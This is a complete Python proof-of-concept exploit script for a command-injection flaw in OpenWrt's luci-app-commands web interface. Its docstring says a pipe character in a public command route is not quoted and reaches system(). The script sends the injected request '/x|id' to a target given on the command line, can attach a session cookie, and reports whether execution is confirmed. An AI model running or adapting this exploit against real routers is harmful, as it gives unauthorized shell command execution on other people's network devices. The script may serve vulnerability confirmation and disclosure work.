#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""OpenWrt luci-app-commands public route + | quoting -> command execution.

Usage: python3 exp.py http://TARGET [cmdid]
Precondition: an admin configured a public+param command in luci-app-commands.
The | is not quoted by commands.uc:132 and reaches system() at :143.
"""
import os
import sys
import urllib.error
import urllib.request

TARGET = (sys.argv[1] if len(sys.argv) > 1 else "http://TARGET").rstrip("/")
CMDID = sys.argv[2] if len(sys.argv) > 2 else "status"
PATH = "/cgi-bin/luci/command/%s/x|id" % CMDID
req = urllib.request.Request(TARGET + PATH)
cookie = os.environ.get("COOKIE", "")
if cookie:
    req.add_header("Cookie", cookie)
try:
    with urllib.request.urlopen(req, timeout=15) as r:
        code, text = r.status, r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:
    code, text = e.code, e.read().decode("utf-8", "replace")
print("[*] %s%s" % (TARGET, PATH))
print("[1] HTTP %s" % code)
print(text[:600])
ok = code == 200 and "uid=" in text
print("RESULT: %s" % ("OPENWRT_COMMANDS_PIPE_INJECTION_CONFIRMED" if ok else "unexpected"))
sys.exit(0 if ok else 1)
